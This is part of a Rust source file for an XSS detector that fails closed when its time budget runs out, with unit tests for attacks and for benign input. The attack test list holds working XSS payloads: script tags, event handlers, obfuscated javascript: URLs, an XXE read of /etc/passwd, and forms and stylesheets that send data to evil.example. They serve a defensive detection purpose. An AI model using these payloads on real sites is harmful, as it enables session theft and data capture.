    if scan_from < end {
        if end - scan_from > 8192 {
            crate::budget::check()?;
        }
        if find_byte(&s[scan_from..end], b'`').is_some() {
            return Ok(true);
        }
        if end - scan_from > 8192 {
            crate::budget::check()?;
        }
        *free_until = (*free_until).max(end);
    }
    Ok(false)
}

/// Returns the reason of the detection, or None. On budget exhaustion the
/// wrapper fails closed with `Some("budget-timeout")`; callers that can
/// distinguish inconclusive from a match use [`try_detect`].
pub fn detect(input: &[u8]) -> Option<&'static str> {
    match try_detect(input) {
        Ok(r) => r,
        Err(_) => Some("budget-timeout"),
    }
}

/// Like [`detect`], but reports an exhausted transaction time budget
/// instead of guessing (the operator layer fails closed on it).
pub fn try_detect(input: &[u8]) -> Result<Option<&'static str>, crate::budget::Timeout> {
    if input.len() < 3 {
        return Ok(None);
    }
    // Fast path: no tag, no attribute assignment, no scheme, no entity.
    // (Lazy memchr-style scans: each short-circuits, and the common
    // early-exit detections never pay for the later context checks.
    // A single scalar prescan collecting all flags measured slower:
    // +65..112% on 4 KiB benign, +23% on small hostile.)
    if !has_trigger(input) {
        return Ok(None);
    }
    crate::budget::check()?;
    if let Some(r) = scan(input, Ctx::Data)? {
        return Ok(Some(r));
    }
    // A value placed in a URL attribute (href="INPUT") is dangerous on its own.
    if (input.contains(&b':') || input.contains(&b'&')) && dangerous_url(input) {
        return Ok(Some("script-url"));
    }
    if input.contains(&b'"') {
        if let Some(r) = scan(input, Ctx::Dq)? {
            return Ok(Some(r));
        }
    }
    if input.contains(&b'\'') {
        if let Some(r) = scan(input, Ctx::Sq)? {
            return Ok(Some(r));
        }
    }
    if has_space(input) {
        if let Some(r) = scan(input, Ctx::Unquoted)? {
            return Ok(Some(r));
        }
    }
    crate::budget::check()?;
    Ok(None)
}

#[cfg(test)]
mod tests {
    use super::detect;

    #[test]
    fn attacks_are_detected() {
        let attacks = [
            "<script>alert(1)</script>",
            "<ScRiPt src=//x.y/z.js>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "<a href=\"jav&#x09;ascript:alert(1)\">x</a>",
            "<a href='&#106;avascript:alert(1)'>",
            "<iframe src=data:text/html,<script>alert(1)</script>>",
            "\" onmouseover=\"alert(1)",
            "' autofocus onfocus='alert(1)",
            "x onclick=alert(1) y",
            "javascript:alert(document.cookie)",
            "  JaVaScRiPt:alert(1)",
            "<div style=\"width:expression(alert(1))\">",
            "<body onload=alert(1)>",
            "<details open ontoggle=alert(1)>",
            "<math><mtext></mtext></math>",
            "<x:script xmlns:x=\"http://www.w3.org/1999/xhtml\">alert(1)</x:script>",
            "<!--[if gte IE 4]><script>alert(1)</script><![endif]-->",
            "<input type=text value=x onfocus=alert(1) autofocus>",
            // libinjection parity: DOCTYPE and bogus-comment declarations
            "<!DOCTYPE html>",
            "x <!doctype html><p>",
            "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">",
            "<?import namespace=\"t\" implementation=\"#default#time2\">",
            "<?xml version=\"1.0\"?><x/>",
            "<!-- a`b -->",
            "<!xml-stylesheet href=x>",
            "<div style=\"xss:expr/*XSS*/ession(alert(1))\">",
            "<img/src=x onerror=alert(1)>",
            // conditional tags with dangerous attributes/content
            "<form action=\"https://evil.example/collect\"><input name=\"p\"></form>",
            "<form action=\"//evil.example/collect\"><input></form>",
            "<form><button formaction=\"https://evil.example/x\">go</button></form>",
            "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(1)\">",
            "<meta http-equiv=\"ref&#114;esh\" content=\"0;url=//evil.example\">",
            "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\">",
            "<link rel=\"stylesheet\" href=\"data:text/css,body{background:red}\">",
            "<link rel=\"import\" href=\"/x.html\">",
            "<base href=\"https://evil.example/\">",
            "<style>p { width: expression(alert(1)); }</style>",
            "<style>@import url(\"https://evil.example/x.css\");</style>",
            "<style>.a { background: url(//evil.example/track.png); }</style>",
            "<svg><script>alert(1)</script></svg>",
            "<svg><a xlink:href=\"javascript:alert(1)\"><text>x</text></a></svg>",
            "<math><annotation-xml encoding=\"text/html\"><script>alert(1)</script></annotation-xml></math>",
            "<template><img src=x onerror=alert(1)></template>",
            "<noscript><a href=\"javascript:alert(1)\">x</a></noscript>",
            "<marquee onstart=alert(1)>x</marquee>",
        ];
        for a in attacks {
            assert!(detect(a.as_bytes()).is_some(), "missed: {a}");
        }
    }

    #[test]
    fn expired_budget_is_inconclusive_not_a_pass() {
        let _g = crate::budget::enter(Some(std::time::Instant::now() - std::time::Duration::from_millis(1)));
        assert!(super::try_detect(b"<div>hello</div>").is_err());
        assert_eq!(super::detect(b"<div>hello</div>"), Some("budget-timeout"));
    }

    #[test]
    fn benign_is_not_flagged() {
        let benign = [
            "1 < 2 and 3 > 2",
            "<b>bold</b> and <i>italic</i>",
            "<a href=\"https://example.com\">link</a>",
            "Tom & Jerry",
            "on monday we go online",
            "email me: a@b.c",
            "x<y",
            "\"quoted\" text with 'single' quotes",
            "<p class=\"note\">hello</p>",
            "The scripting language",
            "onion rings",
            "<!-- plain comment -->",
            "<!-- release notes: fixed a < b comparison -->",
            "<![CDATA[hello]]>",
            "<?php echo 1; ?>",
            "I <!3 you",
            "<!note to self>",
            "</ 3 >",
            // backtick outside a comment is benign text (markdown)
            "use `code` here",
            "<p>`quoted`</p>",
            "<img src=\"data:image/png;base64,iVBORw0KGgo=\">",
            "<a href=\"data:application/pdf;base64,JVBERi0=\">pdf</a>",
            // conditional tags with benign attributes/content
            "<form action=\"/search\"><input name=\"q\"></form>",
            "<meta charset=\"utf-8\">",
            "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">",
            "<link rel=\"stylesheet\" href=\"/a.css\">",
            "<link rel=\"canonical\" href=\"https://example.com/page\">",
            "<base href=\"/\">",
            "<style>p { color: red; }</style>",
            "<style>.a { background: url(/img/bg.png); }</style>",
            "<svg><circle cx=\"5\" cy=\"5\" r=\"4\"></circle></svg>",
            "<math><mi>x</mi><mo>+</mo><mi>y</mi></math>",
            "<template><p>hi</p></template>",
            "<noscript><p>enable js</p></noscript>",
            "<marquee>hello</marquee>",
        ];
        for b in benign {
            assert!(
                detect(b.as_bytes()).is_none(),
                "false positive: {b} -> {:?}",
                detect(b.as_bytes())
            );
        }
    }
}
